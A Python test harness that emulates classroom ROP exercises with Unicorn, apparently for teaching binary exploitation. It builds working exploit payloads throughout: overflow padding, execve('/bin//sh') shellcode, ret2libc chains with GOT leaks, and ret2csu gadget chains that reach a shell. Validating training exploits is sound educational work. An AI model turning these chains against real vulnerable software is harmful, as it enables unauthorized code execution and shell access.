#!/usr/bin/env python3
"""Dynamic ROP validation with Unicorn on macOS and other non-Linux hosts.

The harness executes the supplied machine code and ROP chains, but stubs the
small set of libc functions needed by each exercise. It verifies control flow,
arguments, and system-call state; it does not claim to create a real shell.
"""
import sys
from pathlib import Path

from pwn import ELF, ROP, context, flat, p32, p64
from unicorn import (
    Uc,
    UcError,
    UC_ARCH_X86,
    UC_HOOK_CODE,
    UC_HOOK_INTR,
    UC_MODE_32,
    UC_MODE_64,
)
from unicorn.x86_const import (
    UC_X86_REG_EAX,
    UC_X86_REG_EBP,
    UC_X86_REG_EIP,
    UC_X86_REG_ESP,
    UC_X86_REG_RAX,
    UC_X86_REG_RBP,
    UC_X86_REG_RDI,
    UC_X86_REG_RDX,
    UC_X86_REG_RIP,
    UC_X86_REG_RSI,
    UC_X86_REG_RSP,
    UC_X86_REG_EBX,
    UC_X86_REG_ECX,
    UC_X86_REG_EDX,
)

ROOT = Path(__file__).resolve().parent
STACK_BASE = 0xFF000000
STACK_SIZE = 0x200000
context.log_level = "error"


class Emulator:
    def __init__(self, binary, bits):
        self.binary = Path(binary)
        self.bits = bits
        self.word = bits // 8
        self.elf = ELF(str(self.binary), checksec=False)
        context.binary = self.elf
        self.uc = Uc(UC_ARCH_X86, UC_MODE_32 if bits == 32 else UC_MODE_64)
        self.handlers = {}
        self.trace = []
        self.result = {}
        self._map_segments()
        self.uc.mem_map(STACK_BASE, STACK_SIZE)
        # Match the ABI entry alignment used by the Linux process startup.
        self.stack_top = STACK_BASE + STACK_SIZE - 0x1000 + (0xC if bits == 32 else 0x8)
        self.sp = self.stack_top
        self.bp = 0
        self.pack(self.stack_top, 0xDEADBEEF)
        self.uc.hook_add(UC_HOOK_CODE, self._hook_code)
        self.uc.hook_add(UC_HOOK_INTR, self._hook_interrupt)
        self.interrupt_handler = None

    def _map_segments(self):
        pages = set()
        for segment in self.elf.segments:
            header = segment.header
            if header.p_type != "PT_LOAD":
                continue
            start = header.p_vaddr & ~0xFFF
            end = (header.p_vaddr + header.p_memsz + 0xFFF) & ~0xFFF
            for page in range(start, end, 0x1000):
                if page not in pages:
                    self.uc.mem_map(page, 0x1000)
                    pages.add(page)
            self.uc.mem_write(header.p_vaddr, segment.data())

    def map_page(self, address):
        page = address & ~0xFFF
        try:
            self.uc.mem_map(page, 0x1000)
        except UcError as error:
            if "already mapped" not in str(error).lower():
                # Unicorn does not expose a portable mapped-page query. Writes
                # below will still fail loudly if the page is genuinely absent.
                pass

    def add_stub(self, address):
        self.map_page(address)
        self.uc.mem_write(address, b"\xC3")

    @property
    def sp(self):
        return self.uc.reg_read(UC_X86_REG_ESP if self.bits == 32 else UC_X86_REG_RSP)

    @sp.setter
    def sp(self, value):
        self.uc.reg_write(UC_X86_REG_ESP if self.bits == 32 else UC_X86_REG_RSP, value)

    @property
    def ip(self):
        return self.uc.reg_read(UC_X86_REG_EIP if self.bits == 32 else UC_X86_REG_RIP)

    @ip.setter
    def ip(self, value):
        self.uc.reg_write(UC_X86_REG_EIP if self.bits == 32 else UC_X86_REG_RIP, value)

    @property
    def bp(self):
        return self.uc.reg_read(UC_X86_REG_EBP if self.bits == 32 else UC_X86_REG_RBP)

    @bp.setter
    def bp(self, value):
        self.uc.reg_write(UC_X86_REG_EBP if self.bits == 32 else UC_X86_REG_RBP, value)

    def integer(self, address, size=None):
        size = size or self.word
        return int.from_bytes(self.uc.mem_read(address, size), "little")

    def pack(self, address, value):
        self.uc.mem_write(address, value.to_bytes(self.word, "little"))

    def cstring(self, address, limit=64):
        data = bytes(self.uc.mem_read(address, limit))
        return data.split(b"\x00", 1)[0] + b"\x00"

    def arg(self, number):
        assert self.bits == 32
        return self.integer(self.sp + 4 * number)

    def set_return_value(self, value):
        self.uc.reg_write(UC_X86_REG_EAX if self.bits == 32 else UC_X86_REG_RAX, value)

    def simulate_ret(self):
        target = self.integer(self.sp)
        self.sp = self.sp + self.word
        self.ip = target

    def handler(self, address, callback):
        self.handlers[address] = callback

    def plt_handler(self, symbol, callback):
        self.handler(self.elf.plt[symbol], callback)

    def simple_plt_stub(self, symbol, value=0):
        def callback():
            self.set_return_value(value)
            self.simulate_ret()
        self.plt_handler(symbol, callback)

    def _hook_code(self, uc, address, size, user_data):
        self.trace.append(address)
        self.trace = self.trace[-40:]
        callback = self.handlers.get(address)
        if callback:
            callback()

    def _hook_interrupt(self, uc, intno, user_data):
        if self.interrupt_handler:
            self.interrupt_handler(intno)

    def run(self):
        main = self.elf.symbols["main"]
        try:
            self.uc.emu_start(main, 0xFFFFFFFF if self.bits == 32 else 0xFFFFFFFFFFFFFFFF, count=200000)
        except UcError as error:
            raise RuntimeError(
                "%s failed: %s ip=%#x sp=%#x trace=%s" % (
                    self.binary.name,
                    error,
                    self.ip,
                    self.sp,
                    [hex(item) for item in self.trace],
                )
            )


def add_gets_stub(emu, payload_provider):
    calls = {"count": 0}

    def gets():
        destination = emu.arg(1)
        index = calls["count"]
        calls["count"] += 1
        payload = payload_provider(index)
        emu.uc.mem_write(destination, payload + b"\x00")
        emu.result["gets_%d_destination" % index] = destination
        emu.set_return_value(destination)
        emu.simulate_ret()

    emu.plt_handler("gets", gets)
    emu.result["gets_calls"] = calls


def check_system(emu, expected_address=None, return_to_exit=False):
    def system():
        argument = emu.arg(1)
        value = emu.cstring(argument)
        if expected_address is not None:
            assert argument == expected_address, (hex(argument), hex(expected_address))
        assert value.startswith(b"/bin/sh"), value
        emu.result["system_argument"] = argument
        emu.result["system_string"] = value
        if return_to_exit:
            emu.simulate_ret()
        else:
            emu.uc.emu_stop()

    return system


def run_ret2text():
    emu = Emulator(ROOT / "classroom/ret2text/ret2text", 32)
    target = emu.elf.symbols["secure"] + 0x3D
    payload = flat(b"A" * 112, target)
    for symbol in ("setvbuf", "printf", "puts"):
        if symbol in emu.elf.plt:
            emu.simple_plt_stub(symbol)
    add_gets_stub(emu, lambda index: payload)
    emu.plt_handler("system", check_system(emu))
    emu.run()
    assert emu.result["system_string"] == b"/bin/sh\x00"
    print("ret2text: reached system with /bin/sh; target=%#x" % target)
    return emu.result


def run_ret2shellcode():
    emu = Emulator(ROOT / "classroom/ret2shellcode/ret2shellcode", 32)
    # execve("/bin//sh", NULL, NULL), 23 bytes, no assembler required.
    shellcode = bytes.fromhex("31c031d231c9682f2f7368682f62696e89e3b00bcd80")
    buf2 = emu.elf.symbols["buf2"]
    payload = shellcode.ljust(112, b"A") + p32(buf2)
    for symbol in ("setvbuf", "printf", "puts"):
        if symbol in emu.elf.plt:
            emu.simple_plt_stub(symbol)
    add_gets_stub(emu, lambda index: payload)

    def strncpy():
        destination, source, count = emu.arg(1), emu.arg(2), emu.arg(3)
        data = bytes(emu.uc.mem_read(source, count))
        emu.uc.mem_write(destination, data)
        emu.result["strncpy"] = (destination, source, count)
        emu.set_return_value(destination)
        emu.simulate_ret()

    def interrupt(intno):
        if intno != 0x80:
            return
        eax = emu.uc.reg_read(UC_X86_REG_EAX)
        ebx = emu.uc.reg_read(UC_X86_REG_EBX)
        ecx = emu.uc.reg_read(UC_X86_REG_ECX)
        edx = emu.uc.reg_read(UC_X86_REG_EDX)
        value = emu.cstring(ebx)
        assert (eax, ecx, edx) == (11, 0, 0), (eax, ecx, edx)
        assert value == b"/bin//sh\x00", value
        eip = emu.uc.reg_read(UC_X86_REG_EIP)
        emu.result.update(eip=eip, eax=eax, ebx=ebx, ecx=ecx, edx=edx, string=value)
        emu.uc.emu_stop()

    emu.plt_handler("strncpy", strncpy)
    emu.interrupt_handler = interrupt
    emu.run()
    assert buf2 <= emu.result.get("eip", 0) < buf2 + 100, f"eip outside buf2: {emu.result.get('eip')}"
    assert emu.result.get("eax") == 11, f"unexpected eax: {emu.result.get('eax')}"
    assert emu.result.get("ecx") == 0 and emu.result.get("edx") == 0
    assert emu.result.get("string") == b"/bin//sh\x00"
    print("ret2shellcode: shellcode reached int 0x80 inside buf2; eax=11, string=/bin//sh, ecx=edx=0")
    return emu.result


def run_ret2libc1():
    emu = Emulator(ROOT / "classroom/ret2libc1/ret2libc1", 32)
    system = emu.elf.plt["system"]
    binsh = next(emu.elf.search(b"/bin/sh\x00"))
    payload = flat(b"A" * 112, system, 0xDEADBEEF, binsh)
    for symbol in ("setvbuf", "printf", "puts"):
        if symbol in emu.elf.plt:
            emu.simple_plt_stub(symbol)
    add_gets_stub(emu, lambda index: payload)
    emu.plt_handler("system", check_system(emu, binsh))
    emu.run()
    print("ret2libc1: system@plt received /bin/sh at %#x" % binsh)
    return emu.result


def run_ret2libc2():
    emu = Emulator(ROOT / "classroom/ret2libc2/ret2libc2", 32)
    gets = emu.elf.plt["gets"]
    system = emu.elf.plt["system"]
    buf2 = emu.elf.symbols["buf2"]
    pop_ebx = ROP(emu.elf).find_gadget(["pop ebx", "ret"]).address
    payload = flat(b"A" * 112, gets, pop_ebx, buf2, system, 0xDEADBEEF, buf2)

    def second_input(index):
        assert index <= 1, "unexpected extra gets call"
        return payload if index == 0 else b"/bin/sh\x00"

    for symbol in ("setvbuf", "printf", "puts"):
        if symbol in emu.elf.plt:
            emu.simple_plt_stub(symbol)
    add_gets_stub(emu, second_input)
    emu.plt_handler("system", check_system(emu, buf2))
    emu.run()
    assert emu.result["gets_calls"]["count"] == 2
    print("ret2libc2: two gets calls completed; system received buf2 containing /bin/sh")
    return emu.result


def run_ret2libc3():
    emu = Emulator(ROOT / "classroom/ret2libc3/ret2libc3", 32)
    libc = ELF(str(ROOT / "classroom/ret2libc3/libc.so"), checksec=False)
    libc_base = 0xF7500000
    leaked_address = libc_base + libc.symbols["__libc_start_main"]
    system_address = libc_base + libc.symbols["system"]
    exit_address = libc_base + libc.symbols["exit"]
    binsh_address = libc_base + next(libc.search(b"/bin/sh\x00"))
    for address in (leaked_address, system_address, exit_address):
        emu.add_stub(address)
    emu.map_page(binsh_address)
    emu.uc.mem_write(binsh_address, b"/bin/sh\x00")

    puts = emu.elf.plt["puts"]
    main = emu.elf.symbols["main"]
    start = emu.elf.symbols["_start"]
    start_got = emu.elf.got["__libc_start_main"]
    emu.pack(start_got, leaked_address)
    payload1 = flat(b"A" * 112, puts, start, start_got)
    state = {"leaked": None, "payload2": None, "restarts": 0}

    def second_input(index):
        if index == 0:
            return payload1
        assert index == 1 and state["payload2"] is not None
        return state["payload2"]

    def puts_handler():
        argument = emu.arg(1)
        if argument == start_got:
            leaked = emu.integer(start_got)
            base = leaked - libc.symbols["__libc_start_main"]
            assert base == libc_base and base & 0xFFF == 0
            state["leaked"] = leaked
            state["payload2"] = flat(
                b"A" * 112,
                base + libc.symbols["system"],
                base + libc.symbols["exit"],
                base + next(libc.search(b"/bin/sh\x00")),
            )
            emu.result["libc_base"] = base
        emu.set_return_value(0)
        emu.simulate_ret()

    def restart_handler():
        # Model __libc_start_main invoking main with the normal ABI alignment.
        state["restarts"] += 1
        emu.sp = emu.stack_top
        emu.pack(emu.stack_top, 0xDEADBEEF)
        emu.bp = 0
        emu.ip = main

    def exit_handler():
        emu.result["clean_exit"] = True
        emu.uc.emu_stop()

    for symbol in ("setvbuf", "printf"):
        if symbol in emu.elf.plt:
            emu.simple_plt_stub(symbol)
    add_gets_stub(emu, second_input)
    emu.plt_handler("puts", puts_handler)
    emu.handler(leaked_address, restart_handler)
    emu.handler(system_address, check_system(emu, binsh_address, return_to_exit=True))
    emu.handler(exit_address, exit_handler)
    emu.run()
    assert state["leaked"] == leaked_address
    assert state["restarts"] == 1
    assert emu.result.get("clean_exit")
    assert emu.result["gets_calls"]["count"] == 2
    print("ret2libc3: leaked=%#x base=%#x system=%#x; _start restart, two 112-byte stages and clean exit passed" % (
        leaked_address, libc_base, system_address
    ))
    return emu.result


def run_ret2csu():
    emu = Emulator(ROOT / "ret2csu/level5", 64)
    libc = ELF(str(ROOT / "ret2csu/libc.so.6"), checksec=False)
    libc_base = 0x700000000000
    write_address = libc_base + libc.symbols["write"]
    read_address = libc_base + libc.symbols["read"]
    execve_address = libc_base + libc.symbols["execve"]
    for address in (write_address, read_address, execve_address):
        emu.add_stub(address)

    main = emu.elf.symbols["main"]
    bss = emu.elf.bss()
    write_got = emu.elf.got["write"]
    read_got = emu.elf.got["read"]
    emu.pack(write_got, write_address)
    emu.pack(read_got, read_address)
    csu_init = emu.elf.symbols["__libc_csu_init"]
    csu_call = csu_init + 0x40
    csu_pop = csu_init + 0x5A
    assert (csu_call, csu_pop) == (0x400600, 0x40061A)

    def chain(r12, r13, r14, r15):
        return flat(
            b"A" * 136,
            csu_pop,
            0, 1, r12, r13, r14, r15,
            csu_call,
            b"B" * 0x38,
            main,
        )

    payload1 = chain(write_got, 8, write_got, 1)
    payload2 = chain(read_got, 16, bss, 0)
    payload3 = chain(bss, 0, 0, bss + 8)
    state = {"round": 0, "leaked": None, "stage2": False}

    def write_handler():
        fd = emu.uc.reg_read(UC_X86_REG_RDI)
        buffer = emu.uc.reg_read(UC_X86_REG_RSI)
        count = emu.uc.reg_read(UC_X86_REG_RDX)
        if buffer == write_got and count == 8:
            assert fd == 1
            leaked = emu.integer(write_got)
            base = leaked - libc.symbols["write"]
            assert base == libc_base and base & 0xFFF == 0
            state["leaked"] = leaked
            emu.result["libc_base"] = base
        else:
            assert fd == 1 and count == 13
            assert emu.cstring(buffer).startswith(b"Hello, World")
        emu.set_return_value(count)
        emu.simulate_ret()

    def read_handler():
        fd = emu.uc.reg_read(UC_X86_REG_RDI)
        destination = emu.uc.reg_read(UC_X86_REG_RSI)
        count = emu.uc.reg_read(UC_X86_REG_RDX)
        assert fd == 0
        if destination == bss and count == 16:
            data = p64(execve_address) + b"/bin/sh\x00"
            emu.uc.mem_write(destination, data)
            state["stage2"] = True
            emu.result["bss_write"] = data
        else:
            assert count == 512
            payloads = (payload1, payload2, payload3)
            index = state["round"]
            assert index < len(payloads), "unexpected extra vulnerable read"
            data = payloads[index]
            state["round"] += 1
            emu.uc.mem_write(destination, data)
            count = len(data)
        emu.set_return_value(count)
        emu.simulate_ret()

    def execve_handler():
        filename = emu.uc.reg_read(UC_X86_REG_RDI)
        argv = emu.uc.reg_read(UC_X86_REG_RSI)
        envp = emu.uc.reg_read(UC_X86_REG_RDX)
        value = emu.cstring(filename)
        assert filename == bss + 8 and value == b"/bin/sh\x00"
        assert argv == 0 and envp == 0
        assert state["leaked"] == write_address and state["stage2"]
        assert state["round"] == 3
        emu.result.update(filename=filename, argv=argv, envp=envp, string=value)
        emu.uc.emu_stop()

    emu.handler(write_address, write_handler)
    emu.handler(read_address, read_handler)
    emu.handler(execve_address, execve_handler)
    emu.run()
    print("ret2csu: 3 rounds passed; write leak, 16-byte bss write, execve(/bin/sh,0,0) verified")
    return emu.result


CASES = {
    "ret2text": run_ret2text,
    "ret2shellcode": run_ret2shellcode,
    "ret2libc1": run_ret2libc1,
    "ret2libc2": run_ret2libc2,
    "ret2libc3": run_ret2libc3,
    "ret2csu": run_ret2csu,
}

if __name__ == "__main__":
    selected = sys.argv[1:] or list(CASES)
    for name in selected:
        if name not in CASES:
            raise SystemExit("Unknown case: %s" % name)
        print("[EMULATE] %s" % name)
        CASES[name]()
        print("[PASS] %s (CPU emulation; real Linux shell not claimed)\n" % name)
